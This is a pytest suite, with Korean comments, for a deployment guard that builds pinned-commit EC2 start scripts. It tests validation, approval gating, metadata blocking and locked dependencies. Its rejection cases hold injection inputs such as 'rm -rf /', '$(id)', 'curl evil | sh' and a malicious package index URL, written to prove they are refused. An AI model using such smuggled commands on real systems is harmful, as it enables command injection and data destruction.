"""앱 실행(R2) — 정해진 틀의 시작 스크립트, 값 검사, 설계서·게이트·어댑터·API 연결. AWS는 부르지 않는다(moto)."""
from __future__ import annotations

import base64
import json

import boto3
import pytest
from moto import mock_aws

from server_guard import app_run as ar

SHA = "0123456789abcdef0123456789abcdef01234567"
GOOD = {"source": "https://github.com/jh3779/Stutee", "workdir": "backend", "runtime": "node", "entry": "server.js", "commit": SHA, "install": "npm-ci"}


@pytest.fixture(autouse=True)
def fixed_commit(monkeypatch):
    """설계 준비가 GitHub에서 커밋을 확정하는 대신 정해진 커밋을 받는다(네트워크 없음)."""
    try:
        from server_guard import api
    except ImportError:
        return
    monkeypatch.setattr(api, "COMMIT_RESOLVER", lambda source: SHA)
    monkeypatch.setattr(api, "INSTALL_RESOLVER", lambda source, commit, workdir, runtime: "npm-ci" if runtime == "node" else "none")


def test_a_good_app_passes_and_renders_one_fixed_script():
    assert ar.validate_app(GOOD) is None
    script = ar.render_user_data({**GOOD, "port": 4000})
    assert script.startswith("#!/bin/bash\n") and "git -C /opt/cpc-app/src remote add origin https://github.com/jh3779/Stutee" in script
    assert f"fetch -q --depth 1 origin {SHA}" in script and f'rev-parse HEAD)" = {SHA}' in script and "git clone" not in script
    assert "WorkingDirectory=/opt/cpc-app/src/backend" in script and "ExecStart=/usr/bin/node server.js" in script and "Environment=PORT=4000" in script
    py = ar.render_user_data({"source": "https://github.com/a/b.git", "workdir": "", "runtime": "python", "entry": "app.py", "commit": SHA, "install": "pip-hashes"})
    assert "/opt/cpc-app/venv/bin/python app.py" in py and "requirements.txt" in py


@pytest.mark.parametrize("bad,code", [
    ({**GOOD, "source": "http://github.com/a/b"}, "bad_app_source"),
    ({**GOOD, "source": "https://gitlab.com/a/b"}, "bad_app_source"),
    ({**GOOD, "source": "https://user:token@github.com/a/b"}, "bad_app_source"),
    ({**GOOD, "source": "https://github.com/a/b/../../evil"}, "bad_app_source"),
    ({**GOOD, "source": "https://github.com/a/b;rm -rf /"}, "bad_app_source"),
    ({**GOOD, "source": "https://github.com/a/$(id)"}, "bad_app_source"),
    ({**GOOD, "workdir": "../etc"}, "bad_app_workdir"),
    ({**GOOD, "workdir": "a/$(id)"}, "bad_app_workdir"),
    ({**GOOD, "workdir": "/abs"}, "bad_app_workdir"),
    ({**GOOD, "entry": "server.js; curl evil"}, "bad_app_entry"),
    ({**GOOD, "entry": "app.py"}, "bad_app_entry"),                  # node인데 .py
    ({**GOOD, "runtime": "bash"}, "bad_app_runtime"),
    ({**GOOD, "port": 22}, "bad_app_port"),
    ({**GOOD, "port": "4000"}, "bad_app_port"),
    ({**GOOD, "cmd": "curl evil | sh"}, "bad_app_fields"),
    ({"source": GOOD["source"]}, "bad_app_fields"),
    ("not a dict", "bad_app_shape"),
])
def test_anything_outside_the_fixed_shape_is_refused(bad, code):
    assert ar.validate_app(bad) == code
    with pytest.raises(ValueError):
        ar.render_user_data(bad)


def test_the_app_is_built_from_the_analysis_not_invented():
    profile = {"runtime": "node", "entry": "backend/server.js", "port": "unknown"}
    app, err = ar.build_app(profile, "https://github.com/jh3779/Stutee", SHA, "npm-ci")
    assert err == "" and app == {"source": "https://github.com/jh3779/Stutee", "workdir": "backend", "runtime": "node", "entry": "server.js", "commit": SHA,
                                 "install": "npm-ci"}
    assert ar.build_app({"runtime": "unknown", "entry": "x.js"}, GOOD["source"])[0] is None
    assert ar.build_app({"runtime": "node", "entry": "unknown"}, GOOD["source"])[0] is None
    assert ar.build_app({"runtime": "node", "entry": "a.js", "port": 3000}, GOOD["source"], SHA, "none")[0]["port"] == 3000
    assert ar.build_app({"runtime": "node", "entry": "a.js"}, GOOD["source"], SHA, "pip-hashes")[0] is None   # 실행 방식과 맞지 않는 설치
    assert ar.build_app({"runtime": "node", "entry": "a.js"}, GOOD["source"], None)[0] is None              # 커밋을 모르면 넣지 않는다


# ---- 설계서 변환기·게이트 ----
def _design(app):
    return {"project": "shop", "ttl_days": 1, "access": "ssm",
            "resources": [{"kind": "instance", "params": {"instance_type": "t3.micro", "data_volume_gb": 8, "public_ip": True, "imds": "required", "app": app}}]}


PROFILE = {"project": "shop", "kind": "web_app", "runtime": "node", "framework": "express", "entry": "backend/server.js", "port": "unknown",
           "needs": {"db": "none", "db_engine": "unknown", "storage": "none"}, "evidence": []}


def test_the_design_converter_takes_a_good_app_and_binds_it_into_the_digest():
    from datetime import datetime, timezone
    from server_guard.deployer import prepare_deployment
    now = datetime.now(timezone.utc)
    a = prepare_deployment(PROFILE, _design(GOOD), now=now, owner="o", purpose="p", run_id="aaaaaaaaaaaa")
    b = prepare_deployment(PROFILE, _design({**GOOD, "source": "https://github.com/jh3779/Other"}), now=now, owner="o", purpose="p", run_id="aaaaaaaaaaaa")
    assert a.ok and b.ok and a.deployment.digest != b.deployment.digest
    inst = next(s for s in a.deployment.plan.specs if s.kind == "instance")
    assert inst.params["app"] == GOOD
    assert "https://github.com/jh3779/Stutee" in a.deployment.request_text                 # 승인 요청문에 무엇을 실행하는지 보인다


def test_the_design_converter_refuses_a_bad_app():
    from datetime import datetime, timezone
    from server_guard.deployer import prepare_deployment
    res = prepare_deployment(PROFILE, _design({**GOOD, "source": "https://evil.example/x"}), now=datetime.now(timezone.utc), owner="o", purpose="p")
    assert not res.ok and res.code == "bad_app_spec"


def test_the_gate_refuses_a_bad_app_even_if_it_reached_the_plan():
    from datetime import datetime, timedelta, timezone
    from server_guard.clock import SimClock
    from server_guard.deployer import make_approval, prepare_deployment
    from server_guard.fake_cloud import FakeCloud
    from server_guard.gate import Ledger
    from server_guard.provision import DESIGN_KINDS, ProvisionPolicy, evaluate_provision
    now = datetime.now(timezone.utc)
    dep = prepare_deployment(PROFILE, _design(GOOD), now=now, owner="o", purpose="p").deployment
    inst = next(s for s in dep.plan.specs if s.kind == "instance")
    inst.params["app"] = {**GOOD, "entry": "server.js; curl evil"}               # 계획이 만들어진 뒤 바뀐 경우 — 지문을 새로 맞춰 게이트의 앱 검사만 남긴다
    from dataclasses import replace
    from server_guard.provision import plan_digest
    dep = replace(dep, digest=plan_digest(dep.plan, profile=dep.profile, design=dep.design))
    approval = make_approval(dep, request_id="r", approver="owner", policy_version="v", now=now)
    d = evaluate_provision(cloud=FakeCloud(SimClock()), ledger=Ledger(), approval=approval, plan=dep.plan, now=now, policy_version="v",
                           approvers=frozenset({"owner"}), policy=ProvisionPolicy(supported_kinds=DESIGN_KINDS), profile=dep.profile, design=dep.design)
    assert d.verdict.value == "DENY" and d.code == "bad_app_spec", d


# ---- 어댑터: 실제 RunInstances에 시작 스크립트가 실린다(moto) ----
@mock_aws
def test_the_adapter_sends_the_script_as_user_data(monkeypatch):
    for k in ("AWS_ACCESS_KEY_ID", "AWS_SECRET_ACCESS_KEY"):
        monkeypatch.setenv(k, "testing")
    from server_guard.boto3_cloud import Boto3Cloud
    from server_guard.model import ResourceSpec
    region = "ap-southeast-2"
    ec2 = boto3.client("ec2", region_name=region)
    image = ec2.describe_images(Owners=["amazon"])["Images"][0]["ImageId"]
    cloud = Boto3Cloud(region)
    iid = cloud.create(ResourceSpec("instance", tags={"env": "test"}, params={"instance_type": "t3.micro", "image_id": image, "app": {**GOOD, "port": 4000}}))
    raw = ec2.describe_instance_attribute(InstanceId=iid, Attribute="userData")["UserData"]["Value"]
    assert f"fetch -q --depth 1 origin {SHA}" in base64.b64decode(raw).decode()
    timed = Boto3Cloud(region, self_terminate_minutes=50)                      # 실제 배포 모드: 종료 예약을 먼저, 그 뒤 앱 스크립트(한 스크립트)
    iid = timed.create(ResourceSpec("instance", tags={"env": "test"}, params={"instance_type": "t3.micro", "image_id": image, "app": {**GOOD, "port": 4000}}))
    script = base64.b64decode(ec2.describe_instance_attribute(InstanceId=iid, Attribute="userData")["UserData"]["Value"]).decode()
    assert script.count("#!/bin/bash") == 1 and script.index("shutdown -h +50") < script.index("nft add table") < script.index(f"origin {SHA}")
    assert ec2.describe_instance_attribute(InstanceId=iid, Attribute="instanceInitiatedShutdownBehavior")["InstanceInitiatedShutdownBehavior"]["Value"] == "terminate"


# ---- API: 설계 준비에 저장소 주소를 주면 분석 결과로 app을 만든다 ----
def test_prepare_with_a_repository_puts_the_app_into_the_plan(monkeypatch):
    pytest.importorskip("fastapi")
    from fastapi.testclient import TestClient
    from server_guard import api, web_auth as wa, web_backend as wb
    monkeypatch.setattr(api, "BACKEND", wb.make_backend({wb.ENV_WEB_BACKEND: "engine"}))
    monkeypatch.setattr(api, "AUTH", wa.WebAuth.from_env({}))
    c = TestClient(api.app, base_url="http://127.0.0.1", headers={"Origin": "http://127.0.0.1:5173"})
    files = [("files", ("shop/backend/package.json", b'{"dependencies":{"express":"^5"}}', "text/plain")),
             ("files", ("shop/backend/server.js", b"require('express')().listen(4000)\n", "text/plain"))]
    a = c.post("/api/analyze/upload", files=files).json()
    ok = c.post("/api/design/prepare", json={"profile": a["profile"], "design_text": a["design_text"], "app_source": "https://github.com/jh3779/Stutee"}).json()
    inst = next(s for s in ok["specs"] if s["kind"] == "instance")
    assert inst["params"]["app"] == {"source": "https://github.com/jh3779/Stutee", "workdir": "backend", "runtime": "node", "entry": "server.js", "port": 4000,
                                     "commit": SHA, "install": "npm-ci"}
    bad = c.post("/api/design/prepare", json={"profile": a["profile"], "design_text": a["design_text"], "app_source": "https://gitlab.com/x/y"})
    assert bad.status_code == 400 and "GitHub" in bad.json()["detail"]
    plain = c.post("/api/design/prepare", json={"profile": a["profile"], "design_text": a["design_text"]}).json()
    assert "app" not in next(s for s in plain["specs"] if s["kind"] == "instance")["params"]
    assert json.loads(a["design_text"])                                       # 원래 설계서는 그대로


# ---- 앱 응답 확인 ----
def _engine_deploy(monkeypatch, checker=None, app=True):
    pytest.importorskip("fastapi")
    from fastapi.testclient import TestClient
    from server_guard import api, web_auth as wa, web_backend as wb
    backend = wb.make_backend({wb.ENV_WEB_BACKEND: "engine"})
    if checker is not None:
        backend.deploy._app_checker = checker
    monkeypatch.setattr(api, "BACKEND", backend)
    monkeypatch.setattr(api, "AUTH", wa.WebAuth.from_env({}))
    c = TestClient(api.app, base_url="http://127.0.0.1", headers={"Origin": "http://127.0.0.1:5173"})
    files = [("files", ("shop/backend/package.json", b'{"dependencies":{"express":"^5"}}', "text/plain")),
             ("files", ("shop/backend/server.js", b"require('express')().listen(4000)\n", "text/plain"))]
    a = c.post("/api/analyze/upload", files=files).json()
    body = {"profile": a["profile"], "design_text": a["design_text"]}
    if app:
        body["app_source"] = "https://github.com/jh3779/Stutee"
    d = c.post("/api/design/prepare", json=body).json()
    b = c.get("/api/backend").json()
    c.post("/api/deploy/aws/connect", json={"plan_id": d["plan_id"], "role_arn": "arn:aws:iam::123456789012:role/x"})
    assert c.post("/api/deploy/approval/submit", json={"plan_id": d["plan_id"], "digest": d["digest"], "fee_confirmed": True,
                                                       "expected_mode": b["mode"], "server_instance": b["instance"]}).json()["verdict"] == "ALLOW"
    return c, d["plan_id"], {"plan_id": d["plan_id"], "expected_mode": b["mode"], "server_instance": b["instance"]}


@pytest.mark.parametrize("stdout,status", [("CPC-SERVICE=active\nCPC-HTTP=200\n", "ok"), ("CPC-SERVICE=activating\nCPC-HTTP=000\n", "starting"),
                                           ("CPC-SERVICE=failed\nCPC-HTTP=000\n", "failed"), ("", "check_failed")])
def test_the_app_check_reads_the_service_and_http_answer(monkeypatch, stdout, status):
    seen = []
    c, plan_id, guard = _engine_deploy(monkeypatch, checker=lambda pid, sid, cmd: seen.append((pid, sid, cmd)) or {"status": "ran", "stdout": stdout})
    r = c.post("/api/deploy/app-check", json=guard).json()
    assert r["status"] == status
    assert seen and seen[0][0] == plan_id and seen[0][1].startswith("i-") and "systemctl is-active cpc-app" in seen[0][2] and "127.0.0.1:4000" in seen[0][2]
    assert c.get(f"/api/deploy/teardown?plan_id={plan_id}").json()["has_app"] is True


def test_the_app_check_says_why_it_cannot_check(monkeypatch):
    c, _, guard = _engine_deploy(monkeypatch, checker=lambda *a: {"status": "no_plugin"})
    assert c.post("/api/deploy/app-check", json=guard).json()["status"] == "no_plugin"
    c, _, guard = _engine_deploy(monkeypatch)                                  # 가상 환경: 실제 서버가 없다
    assert c.post("/api/deploy/app-check", json=guard).json()["status"] == "not_available"
    c, plan_id, guard = _engine_deploy(monkeypatch, checker=lambda *a: {"status": "ran", "stdout": "CPC-SERVICE=active"}, app=False)
    assert c.post("/api/deploy/app-check", json=guard).json()["status"] == "no_app"
    assert c.get(f"/api/deploy/teardown?plan_id={plan_id}").json()["has_app"] is False



# ---- #223 리뷰: 커밋 고정·메타데이터 차단·확인 실패 구분 ----
@pytest.mark.parametrize("commit", [None, "", "main", "0123456", "Z" * 40, SHA + "0", SHA.upper(), "$(id)" + "0" * 35])
def test_an_app_without_an_exact_commit_is_refused(commit):
    app = {**GOOD, "commit": commit}
    if commit is None:
        app.pop("commit")
    assert ar.validate_app(app) in ("bad_app_commit", "bad_app_fields")
    with pytest.raises(ValueError):
        ar.render_user_data(app)


def test_the_app_user_cannot_reach_instance_metadata():
    script = ar.render_user_data({**GOOD, "port": 4000})
    assert "meta skuid cpcapp ip daddr 169.254.169.254 reject" in script and "meta skuid cpcapp ip6 daddr fd00:ec2::254 reject" in script
    assert "IPAddressDeny=169.254.169.254 fd00:ec2::254" in script
    first_app_user_step = script.index("sudo -u cpcapp")
    assert script.index("nft add rule inet cpc out meta skuid cpcapp ip daddr") < first_app_user_step   # 앱 사용자가 무엇이든 하기 전에 막는다


class _Res:
    def __init__(self, body: bytes):
        self.body = body

    def read(self, n=-1):
        return self.body[:n] if n >= 0 else self.body

    def __enter__(self):
        return self

    def __exit__(self, *a):
        return False


class _Opener:
    def __init__(self, body=b"", error=None):
        self.body, self.error, self.urls = body, error, []

    def open(self, req, timeout=None):
        self.urls.append(req.full_url)
        if self.error:
            raise self.error
        return _Res(self.body)


def test_the_commit_is_resolved_from_github_only():
    op = _Opener(SHA.encode())
    assert ar.resolve_commit("https://github.com/jh3779/Stutee.git", opener=op) == SHA
    assert op.urls == ["https://api.github.com/repos/jh3779/Stutee/commits/HEAD"]
    with pytest.raises(ValueError):
        ar.resolve_commit("https://gitlab.com/a/b", opener=op)
    with pytest.raises(ValueError):
        ar.resolve_commit("https://github.com/a/b", opener=_Opener(b"<html>"))
    import urllib.error
    with pytest.raises(ValueError, match="HTTP 404"):
        ar.resolve_commit("https://github.com/a/b", opener=_Opener(error=urllib.error.HTTPError("u", 404, "x", None, None)))


def test_prepare_refuses_the_app_when_the_commit_cannot_be_resolved(monkeypatch):
    pytest.importorskip("fastapi")
    from fastapi.testclient import TestClient
    from server_guard import api, web_auth as wa, web_backend as wb

    def fail(source):
        raise ValueError("저장소의 커밋을 확인하지 못했어요(HTTP 404)")
    monkeypatch.setattr(api, "COMMIT_RESOLVER", fail)
    monkeypatch.setattr(api, "BACKEND", wb.make_backend({wb.ENV_WEB_BACKEND: "engine"}))
    monkeypatch.setattr(api, "AUTH", wa.WebAuth.from_env({}))
    c = TestClient(api.app, base_url="http://127.0.0.1", headers={"Origin": "http://127.0.0.1:5173"})
    files = [("files", ("shop/package.json", b'{"dependencies":{"express":"^5"}}', "text/plain")),
             ("files", ("shop/server.js", b"require('express')().listen(4000)\n", "text/plain"))]
    a = c.post("/api/analyze/upload", files=files).json()
    r = c.post("/api/design/prepare", json={"profile": a["profile"], "design_text": a["design_text"], "app_source": "https://github.com/a/b"})
    assert r.status_code == 400 and "커밋" in r.json()["detail"]


@pytest.mark.parametrize("out,status", [({"status": "ran", "stdout": "", "error": "TimeoutExpired"}, "check_failed"),
                                        ({"status": "ran", "stdout": "", "returncode": 255}, "check_failed"),
                                        ({"status": "ran", "stdout": "garbage", "returncode": 0}, "check_failed"),
                                        ({"status": "ran", "stdout": "CPC-SERVICE=activating\n", "error": "TimeoutExpired"}, "check_failed"),
                                        ({"status": "ran", "stdout": "CPC-SERVICE=activating\n", "returncode": 1}, "check_failed"),
                                        ({"status": "ran", "stdout": "CPC-SERVICE=inactive\n", "returncode": 0}, "starting")])
def test_a_failed_check_is_not_shown_as_still_starting(monkeypatch, out, status):
    c, _, guard = _engine_deploy(monkeypatch, checker=lambda *a: out)
    assert c.post("/api/deploy/app-check", json=guard).json()["status"] == status


def test_an_app_still_off_long_after_the_deploy_is_a_failure(monkeypatch):
    pytest.importorskip("fastapi")                    # `api`를 `_engine_deploy`보다 먼저 불러오므로 여기서 건너뛴다(fastapi 없는 환경)
    from server_guard import api
    c, plan_id, guard = _engine_deploy(monkeypatch, checker=lambda *a: {"status": "ran", "stdout": "CPC-SERVICE=inactive\n", "returncode": 0})
    st = api.BACKEND.deploy._state[plan_id]
    st["executed_at"] = st["executed_at"] - __import__("datetime").timedelta(minutes=30)
    r = c.post("/api/deploy/app-check", json=guard).json()
    assert r["status"] == "failed" and "30" not in r["message"] and "10분" in r["message"]



# ---- #223 리뷰 2: 의존성도 승인한 커밋의 잠금·해시 파일로만 ----
def test_dependencies_install_only_from_the_lock_file():
    node = ar.render_user_data({**GOOD, "port": 4000})
    assert "npm ci --omit=dev" in node and "npm install" not in node
    assert "npm ci" not in ar.render_user_data({**GOOD, "install": "none"})
    py = ar.render_user_data({**GOOD, "runtime": "python", "entry": "app.py", "install": "pip-hashes"})
    assert "pip install --no-input --require-hashes -r requirements.txt" in py
    assert ar.validate_app({**GOOD, "install": "npm-install"}) == "bad_app_install"
    assert ar.validate_app({**GOOD, "runtime": "python", "entry": "app.py", "install": "npm-ci"}) == "bad_app_install"


class _FileOpener:
    """GitHub 파일 조회 대신: 경로 → 내용(없으면 404)."""

    def __init__(self, files: dict[str, bytes]):
        self.files, self.urls = files, []

    def open(self, req, timeout=None):
        import urllib.error
        self.urls.append(req.full_url)
        path = req.full_url.split("/contents/", 1)[1].split("?", 1)[0]
        if path not in self.files:
            raise urllib.error.HTTPError(req.full_url, 404, "x", None, None)
        return _Res(self.files[path])


@pytest.mark.parametrize("files,runtime,expected", [
    ({"backend/package.json": b"{}", "backend/package-lock.json": b"{}"}, "node", "npm-ci"),
    ({"backend/package.json": b"{}", "backend/npm-shrinkwrap.json": b"{}"}, "node", "npm-ci"),
    ({}, "node", "none"),
    ({"backend/requirements.txt": b"flask==3.0.0 --hash=sha256:" + b"c" * 64 + b"\n"}, "python", "pip-hashes"),
    ({}, "python", "none"),
])
def test_the_install_mode_comes_from_the_files_at_the_approved_commit(files, runtime, expected):
    op = _FileOpener(files)
    assert ar.resolve_install(GOOD["source"], SHA, "backend", runtime, opener=op) == expected
    assert all(u.startswith("https://api.github.com/repos/jh3779/Stutee/contents/") and u.endswith(f"?ref={SHA}") for u in op.urls)


@pytest.mark.parametrize("files,runtime", [({"backend/package.json": b"{}"}, "node"), ({"backend/requirements.txt": b"flask>=3\n"}, "python")])
def test_dependency_files_without_a_lock_or_hashes_are_refused(files, runtime):
    with pytest.raises(ValueError, match="고정할 수 없어요|버전 고정"):
        ar.resolve_install(GOOD["source"], SHA, "backend", runtime, opener=_FileOpener(files))


def test_prepare_refuses_the_app_when_dependencies_are_not_locked(monkeypatch):
    pytest.importorskip("fastapi")
    from fastapi.testclient import TestClient
    from server_guard import api, web_auth as wa, web_backend as wb

    def unlocked(source, commit, workdir, runtime):
        raise ValueError("package-lock.json이 없어 설치할 의존성을 고정할 수 없어요")
    monkeypatch.setattr(api, "INSTALL_RESOLVER", unlocked)
    monkeypatch.setattr(api, "BACKEND", wb.make_backend({wb.ENV_WEB_BACKEND: "engine"}))
    monkeypatch.setattr(api, "AUTH", wa.WebAuth.from_env({}))
    c = TestClient(api.app, base_url="http://127.0.0.1", headers={"Origin": "http://127.0.0.1:5173"})
    files = [("files", ("shop/package.json", b'{"dependencies":{"express":"^5"}}', "text/plain")),
             ("files", ("shop/server.js", b"require('express')().listen(4000)\n", "text/plain"))]
    a = c.post("/api/analyze/upload", files=files).json()
    r = c.post("/api/design/prepare", json={"profile": a["profile"], "design_text": a["design_text"], "app_source": "https://github.com/a/b"})
    assert r.status_code == 400 and "package-lock.json" in r.json()["detail"]


def test_the_app_check_statuses_match_the_screen_type():
    pytest.importorskip("fastapi")
    import pathlib
    import re
    import typing
    from server_guard import api
    server = set(typing.get_args(api.AppCheckOut.model_fields["status"].annotation))
    ts = (pathlib.Path(__file__).resolve().parents[3] / "frontend/src/lib/serverGuardApi.ts").read_text(encoding="utf-8")
    block = ts[ts.index("export type AppCheckResponse"):]
    screen = set(re.findall(r"'([a-z_]+)'", block[block.index("status:"):block.index("\n", block.index("status:"))]))
    assert server == screen and "check_failed" in server


# ---- #223 리뷰 3: Python 의존성 파일 전체의 버전·해시 완전성(서버를 만들기 전에) ----
H1, H2 = "a" * 64, "b" * 64
GOOD_REQ = (f"flask==3.0.0 \\\n    --hash=sha256:{H1}\n"
            f"# 주석 줄\n"
            f"werkzeug==3.0.1 --hash=sha256:{H2} --hash=sha256:{H1}\n").encode()


@pytest.mark.parametrize("body", [
    f"flask==3.0.0 --hash=sha256:{H1}\nwerkzeug==3.0.1\n".encode(),                 # 일부에만 해시
    f"flask==3.0.0  # --hash=sha256:{H1}\n".encode(),                                 # 주석 안의 해시
    f"flask>=3 --hash=sha256:{H1}\n".encode(),                                       # 버전이 고정되지 않음
    f"flask==3.0.0 --hash=sha256:abc\n".encode(),                                    # 해시 길이가 틀림
    f"-r other.txt\nflask==3.0.0 --hash=sha256:{H1}\n".encode(),                     # 다른 파일을 끌어옴
    f"--index-url https://evil.example/simple\nflask==3.0.0 --hash=sha256:{H1}\n".encode(),   # 받을 곳을 바꿈
    f"flask==3.0.0 \\\n".encode(),                                                    # 잘린 줄
])
def test_incomplete_python_requirements_are_refused_before_any_server_is_made(body):
    with pytest.raises(ValueError):
        ar.resolve_install(GOOD["source"], SHA, "backend", "python", opener=_FileOpener({"backend/requirements.txt": body}))


def test_complete_python_requirements_with_continuations_are_accepted():
    assert ar.resolve_install(GOOD["source"], SHA, "backend", "python", opener=_FileOpener({"backend/requirements.txt": GOOD_REQ})) == "pip-hashes"
    assert ar.resolve_install(GOOD["source"], SHA, "backend", "python", opener=_FileOpener({"backend/requirements.txt": b"# empty\n"})) == "none"


def test_a_requirements_file_too_big_to_read_whole_is_refused(monkeypatch):
    monkeypatch.setattr(ar, "MAX_REQUIREMENTS_BYTES", 10)
    with pytest.raises(ValueError):
        ar.resolve_install(GOOD["source"], SHA, "backend", "python", opener=_FileOpener({"backend/requirements.txt": GOOD_REQ}))


def test_real_pip_compile_output_is_accepted():
    h = "0123456789abcdef" * 4
    txt = (f"#\n# This file is autogenerated by pip-compile with Python 3.12\n#\nblinker==1.8.2 \\\n    --hash=sha256:{h} \\\n    --hash=sha256:{h}\n    # via flask\n"
           f"colorama==0.4.6 ; platform_system == \"Windows\" \\\n    --hash=sha256:{h}\n    # via click\nflask[async]==3.0.3 \\\n    --hash=sha256:{h}\n    # via -r requirements.in\n")
    assert ar.pinned_requirements(txt) == ["blinker", "colorama", "flask"]


@pytest.mark.parametrize("text", ["flask==3.0.0 \\\r\n", "flask==3.0.0 \\  \n", "flask==3.0.0 \\\t", f"flask==3.0.0 \\\r\n    --hash=sha256:{H1} \\\r\n",
                                  f"flask==3.0.0 --hash=sha256:{H1}\n\\\n", f"flask==3.0.0 --hash=sha256:{H1}\n\\", f"flask==3.0.0 --hash=sha256:{H1}\n  \\  \r\n"])
def test_a_requirements_file_cut_after_a_continuation_is_refused_whatever_the_line_ending(text):
    with pytest.raises(ValueError):
        ar.pinned_requirements(text)


def test_crlf_files_that_are_complete_are_accepted():
    assert ar.pinned_requirements(f"flask==3.0.0 \\\r\n    --hash=sha256:{H1}\r\n") == ["flask"]
